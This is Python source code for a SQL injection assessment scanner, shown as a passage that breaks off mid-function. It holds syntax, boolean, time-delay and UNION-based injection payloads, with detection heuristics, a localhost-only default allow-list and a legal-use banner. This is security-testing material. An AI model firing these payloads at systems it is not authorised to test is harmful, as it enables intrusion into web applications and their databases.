import argparse
import difflib
import html
import json
import logging
import math
import os
import re
import sys
import time
import uuid
from dataclasses import asdict, dataclass, field
from typing import Any, Callable, Dict, List, Optional, Set, Tuple
from urllib.parse import parse_qs, quote, urlencode, urljoin, urlparse, urlunparse

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

VERSION = "3.5"
DEFAULT_USER_AGENT = f"SQLAssessmentEngine/{VERSION} (Security Audit Framework)"
REDIRECT_STATUS_CODES: Set[int] = {301, 302, 303, 307, 308}

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[logging.StreamHandler(sys.stdout)],
)
logger = logging.getLogger("SQLAssessmentEngine")

DISCLAIMER_BANNER = """
================================================================================
                    LEGAL & ETHICAL USE NOTICE
  This tool is the SQL Assessment Engine intended exclusively for authorized
  auditing, defensive analysis, and testing of systems you own or have explicit,
  documented permission to test. Unauthorized scanning of third-party systems
  is illegal and strictly prohibited.
================================================================================
"""

DEFAULT_ALLOWED_HOSTS: Set[str] = {
    "localhost",
    "127.0.0.1",
    "::1",
}

HostEntry = Tuple[str, Optional[int]]

# High-precision database error signatures (precompiled below)
DATABASE_ERROR_SIGNATURES: Dict[str, List[str]] = {
    "MySQL / MariaDB": [
        r"you have an error in your sql syntax",
        r"check the manual that corresponds to your (mysql|mariadb) server version",
        r"mysqlclient\.",
        r"com\.mysql\.jdbc\.exceptions",
        r"warning:\s+mysql[a-z_]*\(",
        r"column count doesn't match value count at row",
        r"table '[^']+' doesn't exist",
    ],
    "PostgreSQL": [
        r"org\.postgresql\.util\.psqlexception",
        r"error:\s+syntax error at or near",
        r"pg_query\(\):\s+query failed",
        r"error:\s+unterminated quoted string",
        r"invalid input syntax for (?:type\s+)?(?:integer|numeric|uuid|boolean|timestamp)",
        r"warning:\s+pg_[a-z_]*\(",
    ],
    "Microsoft SQL Server": [
        r"\[odbc\s+sql\s+server\s+driver\]",
        r"ole db provider for sql server",
        r"unclosed quotation mark after the character string",
        r"syntax error in query expression",
        r"microsoft ole db provider for odbc drivers",
        r"cannot initialize the data source object of ole db provider",
        r"\[sql server\]line \d+: incorrect syntax near",
    ],
    "Oracle": [
        r"\bora-[0-9]{5}\b",
        r"quoted string not properly terminated",
        r"oracle\.jdbc\.driver",
        r"sql command not properly ended",
    ],
    "SQLite": [
        r"sqlite3\.operationalerror",
        r"sqlite_error",
        r'near "[^"\r\n]{1,64}": syntax error',
        r"unrecognized token:",
    ],
    "IBM DB2": [
        r"cli driver.*db2",
        r"db2 sql error",
        r"\bsqlcode=[0-9\-]+\b",
    ],
    "Generic SQL Engine Leak": [
        r"syntax error in sql statement",
        r"unexpected end of sql command",
        r"sqlstate\[\d+\]",
        r"unhandled exception.*sql(exception|query)",
    ],
}

COMPILED_DB_SIGNATURES: Dict[str, List[Tuple[str, re.Pattern[str]]]] = {
    db_name: [(pattern, re.compile(pattern, re.IGNORECASE)) for pattern in patterns]
    for db_name, patterns in DATABASE_ERROR_SIGNATURES.items()
}

SYNTAX_PROBES: List[Tuple[str, str]] = [
    ("Single Quote", "'"),
    ("Double Quote", '"'),
    ("Backtick", "`"),
    ("Parenthesis Closure", "')"),
    ("Comment Termination", "'--"),
    ("Inline Comment", "/**/"),
    ("Escaped Quote", "\\'"),
    ("Arithmetic Expression", "ARITHMETIC_PROBE"),
]

BOOLEAN_PROBES: List[Tuple[str, str, str, str]] = [
    ("Numeric AND Equality", " AND 1=1", "Numeric AND Falsehood", " AND 1=2"),
    ("String Single Quote True", "' OR 'a'='a", "String Single Quote False", "' OR 'a'='b"),
    ("String Double Quote True", '" OR "a"="a', "String Double Quote False", '" OR "a"="b'),
    ("Parenthesis Boolean True", "') OR ('1'='1", "Parenthesis Boolean False", "') OR ('1'='2"),
    ("Numeric OR True", " OR 1=1", "Numeric OR False", " OR 1=2"),
]

TIME_PROBES: List[Tuple[str, str, float]] = [
    ("MySQL Sleep String", "' OR (SELECT SLEEP(5))=0-- -", 5.0),
    ("MySQL Sleep Numeric", " AND (SELECT SLEEP(5))", 5.0),
    ("PostgreSQL Sleep String", "'; SELECT pg_sleep(5)--", 5.0),
    ("PostgreSQL Sleep Expression", "' AND (SELECT 1 FROM pg_sleep(5))--", 5.0),
    ("MSSQL WaitFor Delay", "'; WAITFOR DELAY '0:0:5'--", 5.0),
    ("Oracle Sleep Delay", "' AND 1=dbms_pipe.receive_message('RDS', 5)--", 5.0),
    ("Generic Sleep Function", "' OR SLEEP(5)--", 5.0),
    ("Parenthesis Sleep Probe", "') OR (SELECT SLEEP(5))=0--", 5.0),
]


def _coerce_url_string(raw_input: str) -> Tuple[str, bool]:
    """Ensure a host or URL string can be parsed by urlparse, preserving bare IPv6 literals."""
    trimmed = raw_input.strip()
    has_scheme = "://" in trimmed
    if has_scheme:
        return trimmed, True
    if trimmed.count(":") > 1 and not trimmed.startswith("["):
        return f"http://[{trimmed}]", False
    return f"http://{trimmed}", False


def parse_host_entry(host_input: str) -> Optional[HostEntry]:
    """Parse an allow-list entry or URL into (lowercase_hostname, port_or_None).

    - Bare hostnames without a port (e.g. ``localhost``, ``::1``, ``example.com``)
      yield ``port=None`` (matching any port on that host).
    - Entries with an explicit port (e.g. ``staging.example.com:8080``) match
      only that port.
    - Full URLs with a scheme and no explicit port imply the scheme default port
      (80 for HTTP, 443 for HTTPS).
    """
    trimmed = host_input.strip()
    if not trimmed:
        return None
    candidate, has_scheme = _coerce_url_string(trimmed)
    try:
        parsed = urlparse(candidate)
        hostname = parsed.hostname
        port = parsed.port
    except ValueError:
        return None
    if not hostname:
        return None
    if port is None and has_scheme:
        if parsed.scheme == "https":
            port = 443
        elif parsed.scheme == "http":
            port = 80
    return hostname.lower(), port


def normalize_host(host_input: str) -> str:
    """Format a host/URL input as a canonical lowercase host or host:port string."""
    entry = parse_host_entry(host_input)
    if entry is None:
        return ""
    hostname, port = entry
    if port is not None:
        formatted_host = f"[{hostname}]" if ":" in hostname else hostname
        return f"{formatted_host}:{port}"
    return hostname


def validate_url(url: str) -> bool:
    """Verify URL uses http/https with a valid hostname and optional port."""
    try:
        parsed = urlparse(url)
        _ = parsed.port
    except ValueError:
        return False
    return bool(parsed.scheme in ("http", "https") and parsed.hostname)


def parse_target_components(target_url: str) -> Tuple[str, Dict[str, str], bool]:
    """Split a target URL into a clean base URL, single-value query params, and default flag."""
    parsed = urlparse(target_url)
    base_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
    query_params = parse_qs(parsed.query, keep_blank_values=True)
    if not query_params:
        return base_url, {"id": "1"}, True
    test_params = {
        key: values[0] if values else ""
        for key, values in query_params.items()
    }
    return base_url, test_params, False


def is_ascii_int(value: str) -> bool:
    """Return True strictly for ASCII base-10 integer strings (rejects Unicode digits)."""
    return bool(re.fullmatch(r"-?\d+", value, re.ASCII))


def inject_parameter(
    parameters: Dict[str, Any],
    parameter: str,
    value: str,
) -> Dict[str, Any]:
    """Return a shallow copy of parameters with a single parameter replaced."""
    if parameter not in parameters:
        raise ValueError(f"Parameter '{parameter}' not found in parameters.")
    updated = dict(parameters)
    updated[parameter] = value
    return updated


def format_raw_request(
    base_url: str,
    params: Dict[str, Any],
    compare_params: Optional[Dict[str, Any]] = None,
) -> str:
    """Format a GET request string (and optional comparison query string) for reporting."""
    primary = f"GET {base_url}?{urlencode(params)}"
    if compare_params is None:
        return primary
    return f"{primary} (vs {urlencode(compare_params)})"


def write_text_file(output_path: str, content: str) -> None:
    """Write UTF-8 text content, creating parent directories if needed."""
    parent = os.path.dirname(os.path.abspath(output_path))
    if parent:
        os.makedirs(parent, exist_ok=True)
    with open(output_path, "w", encoding="utf-8") as handle:
        handle.write(content)


def calculate_similarity_ratio(text_a: str, text_b: str) -> float:
    """Compute order-sensitive text similarity using SequenceMatcher.ratio()."""
    return difflib.SequenceMatcher(None, text_a, text_b).ratio()


def compare_responses(
    ref_status: int,
    ref_size: int,
    ref_body: str,
    cand_status: int,
    cand_size: int,
    cand_body: str,
) -> Tuple[bool, int, float, float]:
    """Compare a candidate HTTP response against a reference using byte sizes and similarity."""
    status_changed = cand_status != ref_status
    size_delta = cand_size - ref_size
    size_divergence_ratio = abs(size_delta) / max(ref_size, 1)
    similarity = calculate_similarity_ratio(ref_body, cand_body)
    return status_changed, size_delta, size_divergence_ratio, similarity


def detect_db_errors(body: str) -> Optional[str]:
    """Match response body against precompiled database error signatures."""
    for db_name, compiled_list in COMPILED_DB_SIGNATURES.items():
        for raw_pattern, regex in compiled_list:
            if regex.search(body):
                return f"{db_name} [{raw_pattern}]"
    return None


@dataclass
class Baseline:
    status_code: int
    response_time: float
    response_size: int
    body: str
    jitter_std_dev: float = 0.0
    stability_ratio: float = 1.0
    size_jitter: int = 0


@dataclass
class HeuristicScore:
    syntax_error_detected: bool = False
    status_code_changed: bool = False
    size_divergence_ratio: float = 0.0
    time_delay_detected: bool = False
    time_delay_confirmed: bool = False
    timed_out: bool = False
    content_similarity_ratio: float = 1.0
    boolean_differential_confirmed: bool = False
    size_divergence_threshold: float = 0.35
    similarity_threshold: float = 0.70

    @property
    def is_anomaly(self) -> bool:
        return (
            self.syntax_error_detected
            or self.boolean_differential_confirmed
            or self.time_delay_confirmed
            or self.status_code_changed
            or self.size_divergence_ratio > self.size_divergence_threshold
            or self.content_similarity_ratio < self.similarity_threshold
        )


@dataclass
class ProbeResult:
    parameter: str
    probe_type: str
    probe_value: str
    status_code: int
    response_time: float
    response_size: int
    size_delta: int
    time_delta: float
    db_error_matched: Optional[str]
    heuristics: HeuristicScore
    anomaly_detected: bool
    raw_request: Optional[str] = None
    raw_response_snippet: Optional[str] = None


@dataclass
class UnionEvidence:
    parameter: str
    detected: bool = False
    confidence: str = "None"
    candidate_column_count: Optional[int] = None
    reflected_column_index: Optional[int] = None
    marker_reflected: bool = False
    response_changed: bool = False
    reproducible: bool = False
    database_error: Optional[str] = None
    winning_payload: Optional[str] = None
    status_code: Optional[int] = None
    response_time: Optional[float] = None
    response_size: Optional[int] = None
    reason: str = ""


@dataclass
class AssessmentReport:
    target_url: str
    scan_timestamp: float
    baseline: Dict[str, Any]
    probes_run: int
    anomalies_found: int
    results: List[Dict[str, Any]] = field(default_factory=list)


def build_probe_result(
    *,
    parameter: str,
    probe_type: str,
    probe_value: str,
    baseline: Baseline,
    heuristics: HeuristicScore,
    status_code: int,
    response_time: float,
    response_size: int,
    db_error_matched: Optional[str],
    raw_request: str,
    raw_response_snippet: str,
    anomaly_override: Optional[bool] = None,
) -> ProbeResult:
    """Construct a ProbeResult consistently across all probe strategies."""
    return ProbeResult(
        parameter=parameter,
        probe_type=probe_type,
        probe_value=probe_value,
        status_code=status_code,
        response_time=round(response_time, 4),
        response_size=response_size,
        size_delta=response_size - baseline.response_size,
        time_delta=round(response_time - baseline.response_time, 4),
        db_error_matched=db_error_matched,
        heuristics=heuristics,
        anomaly_detected=heuristics.is_anomaly if anomaly_override is None else anomaly_override,
        raw_request=raw_request,
        raw_response_snippet=raw_response_snippet,
    )


def _is_marker_outside_echoed_payload(body: str, marker: str, payload: str) -> bool:
    """Return True only when marker appears outside echoed copies of the injected payload."""
    if marker not in body:
        return False

    cleaned = body
    variants = (
        payload,
        html.escape(payload, quote=True),
        html.escape(payload, quote=False),
        quote(payload, safe=""),
    )
    for variant in variants:
        if variant:
            cleaned = cleaned.replace(variant, "")

    escaped_marker = re.escape(marker)
    echo_patterns = (
        rf"UNION\s+SELECT[^\r\n]{{0,240}}{escaped_marker}",
        rf"['\"]{escaped_marker}['\"][^\r\n]{{0,120}}(?:NULL|SQLTEST_)",
        rf"(?:NULL|SQLTEST_)[^\r\n]{{0,120}}['\"]{escaped_marker}['\"]",
    )
    for pattern in echo_patterns:
        cleaned = re.sub(pattern, "", cleaned, flags=re.IGNORECASE)

    return marker in cleaned


class UnionDetector:
    """Non-destructive UNION assessment for column discovery and marker reflection."""

    def __init__(
        self,
        send_request: Callable[..., Tuple[Optional[requests.Response], float]],
        error_detector: Callable[[str], Optional[str]] = detect_db_errors,
        similarity_threshold: float = 0.70,
        max_union_columns: int = 10,
    ):
        if max_union_columns < 1:
            raise ValueError("max_union_columns must be at least 1")
        if not 0.0 <= similarity_threshold <= 1.0:
            raise ValueError("similarity_threshold must be between 0.0 and 1.0")

        self.send_request = send_request
        self.error_detector = error_detector
        self.similarity_threshold = similarity_threshold
        self.max_union_columns = max_union_columns

    def _generate_marker(self) -> str:
        return f"SQLTEST_{uuid.uuid4().hex[:10].upper()}"

    def _build_payload(
        self,
        prefix: str,
        suffix: str,
        col_count: int,
        marker_base: str,
        marker_index: Optional[int] = 0,
    ) -> Tuple[str, List[Tuple[int, str]]]:
        """Build either a NULL-padded single-marker or a multi-marker UNION SELECT payload."""
        marker_map: List[Tuple[int, str]] = []
        cols: List[str] = []
        if marker_index is None:
            for idx in range(col_count):
                token = f"{marker_base}_{idx}"
                cols.append(f"'{token}'")
                marker_map.append((idx, token))
        else:
            for idx in range(col_count):
                if idx == marker_index:
                    cols.append(f"'{marker_base}'")
                    marker_map.append((idx, marker_base))
                else:
                    cols.append("NULL")
        return f"{prefix}{','.join(cols)}{suffix}", marker_map

    def _analyze_response(
        self,
        baseline: Baseline,
        response: requests.Response,
        payload: str,
        marker_map: List[Tuple[int, str]],
    ) -> Dict[str, Any]:
        body = response.text
        resp_size = len(response.content)
        status_changed, size_delta, _, similarity = compare_responses(
            baseline.status_code,
            baseline.response_size,
            baseline.body,
            response.status_code,
            resp_size,
            body,
        )
        hit_index: Optional[int] = None
        hit_marker: Optional[str] = None
        for idx, token in marker_map:
            if _is_marker_outside_echoed_payload(body, token, payload):
                hit_index = idx
                hit_marker = token
                break

        noise_floor = max(20, baseline.size_jitter * 2)
        response_changed = (
            status_changed
            or abs(size_delta) > noise_floor
            or similarity < self.similarity_threshold
        )

        return {
            "marker_reflected": hit_marker is not None,
            "hit_index": hit_index,
            "hit_marker": hit_marker,
            "response_changed": response_changed,
            "similarity": similarity,
            "size_delta": size_delta,
            "response_size": resp_size,
            "database_error": self.error_detector(body),
        }

    def _confirm_marker(
        self,
        base_url: str,
        test_params: Dict[str, Any],
        parameter: str,
        prefix: str,
        suffix: str,
        col_count: int,
        hit_index: int,
    ) -> bool:
        """Confirm a reflected marker using a fresh independent token in the winning column."""
        confirm_marker = self._generate_marker()
        confirm_payload, _ = self._build_payload(
            prefix, suffix, col_count, confirm_marker, marker_index=hit_index
        )
        confirm_params = inject_parameter(test_params, parameter, confirm_payload)
        confirm_resp, _ = self.send_request(base_url, params=confirm_params)
        if confirm_resp is None:
            return False
        return _is_marker_outside_echoed_payload(confirm_resp.text, confirm_marker, confirm_payload)

    def assess(
        self,
        base_url: str,
        parameter: str,
        original_value: str,
        baseline: Baseline,
        parameters: Optional[Dict[str, Any]] = None,
    ) -> UnionEvidence:
        test_params = dict(parameters) if parameters else {parameter: original_value}
        if parameter not in test_params:
            test_params[parameter] = original_value

        evidence = UnionEvidence(parameter=parameter)
        if is_ascii_int(original_value):
            contexts = [("-1 UNION SELECT ", "-- -"), (f"{original_value} UNION SELECT ", "-- -")]
        else:
            contexts = [("-1' UNION SELECT ", "-- -"), (f"{original_value}' UNION SELECT ", "-- -")]

        for col_count in range(1, self.max_union_columns + 1):
            # Probe column 0 with NULL padding (strict DBs), and multi-marker for 2+ columns (any rendered col).
            marker_modes: List[Optional[int]] = [0] if col_count == 1 else [None, 0]
            for prefix, suffix in contexts:
                for marker_index in marker_modes:
                    marker_base = self._generate_marker()
                    payload, marker_map = self._build_payload(
                        prefix, suffix, col_count, marker_base, marker_index=marker_index
                    )
                    injected_params = inject_parameter(test_params, parameter, payload)
                    resp, resp_time = self.send_request(base_url, params=injected_params)
                    if resp is None:
                        continue

                    analysis = self._analyze_response(baseline, resp, payload, marker_map)

                    if analysis["marker_reflected"]:
                        hit_idx = int(analysis["hit_index"])
                        reproducible = self._confirm_marker(
                            base_url, test_params, parameter, prefix, suffix, col_count, hit_idx
                        )
                        evidence.detected = True
                        evidence.confidence = "High" if reproducible else "Medium"
                        evidence.candidate_column_count = col_count
                        evidence.reflected_column_index = hit_idx + 1
                        evidence.marker_reflected = True
                        evidence.response_changed = True
                        evidence.reproducible = reproducible
                        evidence.database_error = analysis["database_error"]
                        evidence.winning_payload = payload
                        evidence.status_code = resp.status_code
                        evidence.response_time = resp_time
                        evidence.response_size = analysis["response_size"]
                        evidence.reason = (
                            f"Non-destructive probe marker reflected outside echoed input with "
                            f"{col_count} UNION column(s), column #{hit_idx + 1} "
                            f"(Reproducible: {reproducible})."
                        )
                        return evidence

                    if analysis["response_changed"]:
                        evidence.response_changed = True
                    if analysis["database_error"] and not evidence.database_error:
                        evidence.database_error = analysis["database_error"]

        evidence.reason = "No UNION-based SQL injection indicators detected."
        return evidence


class ScannerEngine:
    def __init__(
        self,
        allowed_hosts: Optional[Set[str]] = None,
        timeout: int = 8,
        retries: int = 2,
        max_redirects: int = 5,
        size_divergence_threshold: float = 0.35,
        similarity_threshold: float = 0.70,
        user_agent: str = DEFAULT_USER_AGENT,
    ):
        if timeout < 1:
            raise ValueError("timeout must be at least 1 second")
        if retries < 0:
            raise ValueError("retries must be non-negative")
        if max_redirects < 0:
            raise ValueError("max_redirects must be non-negative")
        if size_divergence_threshold < 0.0:
            raise ValueError("size_divergence_threshold must be non-negative")
        if not 0.0 <= similarity_threshold <= 1.0:
            raise ValueError("similarity_threshold must be between 0.0 and 1.0")

        raw_allowed = DEFAULT_ALLOWED_HOSTS if allowed_hosts is None else allowed_hosts
        parsed_entries = (parse_host_entry(host) for host in raw_allowed)
        self.allowed_entries: Set[HostEntry] = {entry for entry in parsed_entries if entry is not None}
        self.allowed_hosts: Set[str] = {normalize_host(host) for host in raw_allowed if normalize_host(host)}
        self.timeout = timeout
        self.retries = retries
        self.max_redirects = max_redirects
        self.size_divergence_threshold = size_divergence_threshold
        self.similarity_threshold = similarity_threshold
        self.session = requests.Session()

        # urllib3 handles only transient 502/503/504 status retries; send_request handles timeout retries once.
        retry_strategy = Retry(
            total=retries,
            connect=0,
            read=0,
            redirect=0,
            status=retries,
            backoff_factor=0.3,
            status_forcelist=[502, 503, 504],
            raise_on_status=False,
        )
        adapter = HTTPAdapter(max_retries=retry_strategy)
        self.session.mount("http://", adapter)
        self.session.mount("https://", adapter)
        self.session.headers.update({"User-Agent": user_agent})

    def __enter__(self) -> "ScannerEngine":
        return self

    def __exit__(self, exc_type, exc_val, exc_tb) -> None:
        self.close()

    def close(self) -> None:
        """Close the underlying HTTP session."""
        self.session.close()

    def is_target_allowed(self, url: str) -> bool:
        """Check whether a URL's hostname and effective port match the authorized allow-list."""
        entry = parse_host_entry(url)
        if entry is None:
            return False
        hostname, port = entry
        return (hostname, None) in self.allowed_entries or (hostname, port) in self.allowed_entries

    def _perform_get_with_scoped_redirects(
        self,
        url: str,
        params: Optional[Dict[str, Any]],
        timeout: int,
    ) -> requests.Response:
        """Execute GET while following redirects only if each hop remains within allowed scope."""
        current_url = url
        current_params = params
        for _ in range(self.max_redirects + 1):
            response = self.session.get(
                current_url,
                params=current_params,
                timeout=timeout,
                allow_redirects=False,
            )
            if response.status_code not in REDIRECT_STATUS_CODES:
                return response

            location = response.headers.get("Location")
            if not location:
                return response

            next_url = urljoin(current_url, location)
            if not validate_url(next_url) or not self.is_target_allowed(next_url):
                logger.warning(
                    "Blocked out-of-scope redirect from '%s' to '%s'.",
                    current_url,
                    next_url,
                )
                return response

            current_url = next_url
            current_params = None

        logger.warning("Stopped following redirects after %d hops on '%s'.", self.max_redirects, url)
        return response

    def send_request(
        self,
        url: str,
        params: Optional[Dict[str, Any]] = None,
        timeout: Optional[int] = None,
        max_retries: Optional[int] = None,
    ) -> Tuple[Optional[requests.Response], float]:
        req_timeout = self.timeout if timeout is None else timeout
        retry_limit = self.retries if max_retries is None else max_retries
        attempts = 0

        param_str = f"?{urlencode(params)}" if params else ""
        full_req_url = f"{url}{param_str}"
        logger.debug(">> HTTP Request: GET %s (timeout: %ds, retries: %d)", full_req_url, req_timeout, retry_limit)

        overall_start = time.perf_counter()
        while attempts <= retry_limit:
            try:
                attempt_start = time.perf_counter()
                response = self._perform_get_with_scoped_redirects(url, params, req_timeout)
                response_time = time.perf_counter() - attempt_start

                resp_preview = response.text[:250].replace("\r", " ").replace("\n", " ")
                logger.debug(
                    "<< HTTP Response: GET %s -> Status: %d | Latency: %.4fs | Size: %dB | Preview: %r",
                    full_req_url,
                    response.status_code,
                    response_time,
                    len(response.content),
                    resp_preview,
                )
                return response, response_time
            except requests.exceptions.Timeout as error:
                attempts += 1
                if attempts <= retry_limit:
                    logger.warning(
                        "Timeout on %s (attempt %d/%d), retrying: %s",
                        url,
                        attempts,
                        retry_limit + 1,
                        error,
                    )
                    time.sleep(0.2 * attempts)
                    continue
                elapsed = time.perf_counter() - overall_start
                logger.error(
                    "Request timed out after %d attempt(s) on %s (%.2fs elapsed): %s",
                    attempts,
                    url,
                    elapsed,
                    error,
                )
                return None, elapsed
            except requests.RequestException as error:
                elapsed = time.perf_counter() - overall_start
                logger.error("Request failure on %s: %s", url, error)
                return None, elapsed

        return None, time.perf_counter() - overall_start

    def _compute_effective_thresholds(self, baseline: Baseline) -> Tuple[float, float]:
        """Derive per-scan similarity and size thresholds without mutating engine defaults."""
        eff_similarity = self.similarity_threshold
        eff_size = self.size_divergence_threshold
        if baseline.stability_ratio < self.similarity_threshold:
            logger.warning(
                "Target page exhibits dynamic content / fluctuations (Stability: %.2f%%). "
                "Calibrating similarity threshold for this assessment to suppress false positives.",
                baseline.stability_ratio * 100,
            )
            eff_similarity = min(self.similarity_threshold, max(0.20, baseline.stability_ratio - 0.15))
            eff_size = max(self.size_divergence_threshold, 0.60)
        return eff_similarity, eff_size

    def establish_baseline(self, url: str, sample_count: int = 3) -> Optional[Baseline]:
        """Establish a multi-sample statistical baseline without mutating scanner configuration."""
        samples: List[Tuple[requests.Response, float]] = []
        for idx in range(sample_count):
            resp, resp_time = self.send_request(url)
            if resp is not None:
                samples.append((resp, resp_time))
            if idx < sample_count - 1:
                time.sleep(0.1)

        if not samples:
            return None

        latencies = [s[1] for s in samples]
        avg_latency = sum(latencies) / len(latencies)
        variance = sum((lat - avg_latency) ** 2 for lat in latencies) / len(latencies)
        std_dev = math.sqrt(variance)

        primary_resp, _ = samples[0]
        primary_size = len(primary_resp.content)
        stability_ratio = 1.0
        size_jitter = 0

        if len(samples) > 1:
            stability_scores = [
                calculate_similarity_ratio(primary_resp.text, sample_resp.text)
                for sample_resp, _ in samples[1:]
            ]
            stability_ratio = min(stability_scores)
            size_jitter = max(
                abs(len(sample_resp.content) - primary_size)
                for sample_resp, _ in samples[1:]
            )

        return Baseline(
            status_code=primary_resp.status_code,
            response_time=round(avg_latency, 4),
            response_size=primary_size,
            body=primary_resp.text,
            jitter_std_dev=round(std_dev, 4),
            stability_ratio=round(stability_ratio, 4),
            size_jitter=size_jitter,
        )

    def evaluate_heuristics(
        self,
        baseline: Baseline,
        response: requests.Response,
        response_time: float,
        *,
        boolean_divergence: bool = False,
        time_delay_detected: Optional[bool] = None,
        time_delay_confirmed: bool = False,
        timed_out: bool = False,
        size_threshold: Optional[float] = None,
        similarity_threshold: Optional[float] = None,
        db_error_override: Optional[str] = None,
    ) -> Tuple[HeuristicScore, Optional[str]]:
        eff_size = self.size_divergence_threshold if size_threshold is None else size_threshold
        eff_similarity = self.similarity_threshold if similarity_threshold is None else similarity_threshold

        db_error = db_error_override if db_error_override is not None else detect_db_errors(response.text)
        status_changed, _, size_divergence_ratio, similarity = compare_responses(
            baseline.status_code,
            baseline.response_size,
            baseline.body,
            response.status_code,
            len(response.content),
            response.text,
        )

        if time_delay_detected is None:
            delay_cutoff = max(3.5, baseline.jitter_std_dev * 3.0)
            time_delay_detected = (response_time - baseline.response_time) > delay_cutoff

        heuristics = HeuristicScore(
            syntax_error_detected=bool(db_error),
            status_code_changed=status_changed,
            size_divergence_ratio=round(size_divergence_ratio, 4),
            time_delay_detected=time_delay_detected,
            time_delay_confirmed=time_delay_confirmed,
            timed_out=timed_out,
            content_similarity_ratio=round(similarity, 4),
            boolean_differential_confirmed=boolean_divergence,
            size_divergence_threshold=eff_size,
            similarity_threshold=eff_similarity,
        )
        return heuristics, db_error

    def _run_syntax_probes(
        self,
        base_url: str,
        test_params: Dict[str, str],
        param_name: str,
        orig_val: str,
        baseline: Baseline,
        eff_size: float,
        eff_similarity: float,
    ) -> List[ProbeResult]:
        results: List[ProbeResult] = []
        for probe_label, probe in SYNTAX_PROBES:
            if probe == "ARITHMETIC_PROBE":
                if is_ascii_int(orig_val):
                    probe_display = f"{int(orig_val) + 1}-1"
                    injected_value = probe_display
                else:
                    probe_display = "+0"
                    injected_value = f"{orig_val}+0"
            else:
                probe_display = probe
                injected_value = f"{orig_val}{probe}"

            injected = inject_parameter(test_params, param_name, injected_value)
            resp, resp_time = self.send_request(base_url, params=injected)
            if resp is None:
                continue

            heuristics, db_error = self.evaluate_heuristics(
                baseline,
                resp,
                resp_time,
                size_threshold=eff_size,
                similarity_threshold=eff_similarity,
            )
            results.append(
                build_probe_result(
                    parameter=param_name,
                    probe_type=f"Syntax Probe ({probe_label})",
                    probe_value=probe_display,
                    baseline=baseline,
                    heuristics=heuristics,
                    status_code=resp.status_code,
                    response_time=resp_time,
                    response_size=len(resp.content),
                    db_error_matched=db_error,
                    raw_request=format_raw_request(base_url, injected),
                    raw_response_snippet=resp.text[:300],
                )
            )
        return results

    def _sample_boolean_pair(
        self,
        base_url: str,
        test_params: Dict[str, str],
        param_name: str,
        orig_val: str,
        true_probe: str,
        false_probe: str,
        size_noise_floor: int,
        bool_sim_threshold: float,
    ) -> Optional[Tuple[requests.Response, float, requests.Response, float, bool, Dict[str, Any], Dict[str, Any]]]:
        params_true = inject_parameter(test_params, param_name, f"{orig_val}{true_probe}")
        params_false = inject_parameter(test_params, param_name, f"{orig_val}{false_probe}")
        resp_true, true_time = self.send_request(base_url, params=params_true)
        resp_false, false_time = self.send_request(base_url, params=params_false)
        if resp_true is None or resp_false is None:
            return None

        status_diff, size_diff, _, diff_ratio = compare_responses(
            resp_true.status_code,
            len(resp_true.content),
            resp_true.text,
            resp_false.status_code,
            len(resp_false.content),
            resp_false.text,
        )
        diverged = status_diff or abs(size_diff) > size_noise_floor or diff_ratio < bool_sim_threshold
        return resp_true, true_time, resp_false, false_time, diverged, params_true, params_false

    def _run_boolean_probes(
        self,
        base_url: str,
        test_params: Dict[str, str],
        param_name: str,
        orig_val: str,
        baseline: Baseline,
        eff_size: float,
        eff_similarity: float,
    ) -> List[ProbeResult]:
        results: List[ProbeResult] = []
        size_noise_floor = max(20, baseline.size_jitter * 2)
        bool_sim_threshold = min(0.85, eff_similarity + 0.10)

        for true_label, true_probe, false_label, false_probe in BOOLEAN_PROBES:
            pair = self._sample_boolean_pair(
                base_url,
                test_params,
                param_name,
                orig_val,
                true_probe,
                false_probe,
                size_noise_floor,
                bool_sim_threshold,
            )
            if pair is None:
                continue

            resp_true, true_time, resp_false, _, diverged, params_true, params_false = pair
            boolean_confirmed = False
            if diverged:
                confirm_pair = self._sample_boolean_pair(
                    base_url,
                    test_params,
                    param_name,
                    orig_val,
                    true_probe,
                    false_probe,
                    size_noise_floor,
                    bool_sim_threshold,
                )
                if confirm_pair is not None:
                    resp_true, true_time, resp_false, _, boolean_confirmed, params_true, params_false = confirm_pair

            db_err = detect_db_errors(resp_true.text) or detect_db_errors(resp_false.text)
            heuristics, matched_err = self.evaluate_heuristics(
                baseline,
                resp_true,
                true_time,
                boolean_divergence=boolean_confirmed,
                size_threshold=eff_size,
                similarity_threshold=eff_similarity,
                db_error_override=db_err,
            )
            results.append(
                build_probe_result(
                    parameter=param_name,
                    probe_type=f"Boolean Differential ({true_label} vs {false_label})",
                    probe_value=f"{true_probe} | {false_probe}",
                    baseline=baseline,
                    heuristics=heuristics,
                    status_code=resp_true.status_code,
                    response_time=true_time,
                    response_size=len(resp_true.content),
                    db_error_matched=matched_err,
                    raw_request=format_raw_request(base_url, params_true, compare_params=params_false),
                    raw_response_snippet=resp_true.text[:300],
                )
            )
        return results

    def _run_time_probes(
        self,
        base_url: str,
        test_params: Dict[str, str],
        param_name: str,
        orig_val: str,
        baseline: Baseline,
        eff_size: float,
        eff_similarity: float,
    ) -> List[ProbeResult]:
        results: List[ProbeResult] = []
        for probe_label, probe, expected_delay in TIME_PROBES:
            injected = inject_parameter(test_params, param_name, f"{orig_val}{probe}")
            delay_threshold = max(expected_delay * 0.7, baseline.jitter_std_dev * 3.0)
            if baseline.jitter_std_dev * 3.0 >= expected_delay:
                logger.warning(
                    "High baseline jitter (±%.2fs) reduces reliability of %.1fs time-based probe '%s'.",
                    baseline.jitter_std_dev,
                    expected_delay,
                    probe_label,
                )

            probe_timeout = max(self.timeout, int(baseline.response_time + expected_delay + 4))
            # Disable inner retries so a sleeping payload triggers exactly one request before confirmation.
            resp, resp_time = self.send_request(
                base_url, params=injected, timeout=probe_timeout, max_retries=0
            )
            timed_out = resp is None
            delay_detected = timed_out or (resp_time - baseline.response_time) >= delay_threshold
            time_confirmed = False

            if delay_detected:
                logger.info(
                    "Potential time delay detected for %s (%s). Verifying against network jitter...",
                    param_name,
                    probe_label,
                )
                conf_resp, conf_time = self.send_request(
                    base_url, params=injected, timeout=probe_timeout, max_retries=0
                )
                if conf_resp is not None:
                    conf_delta = conf_time - baseline.response_time
                    if conf_delta >= delay_threshold:
                        time_confirmed = True
                        logger.warning(
                            "Confirmed Time-Based SQLi on '%s' with %s (Delta: +%.2fs)",
                            param_name,
                            probe_label,
                            conf_delta,
                        )
                    else:
                        logger.info(
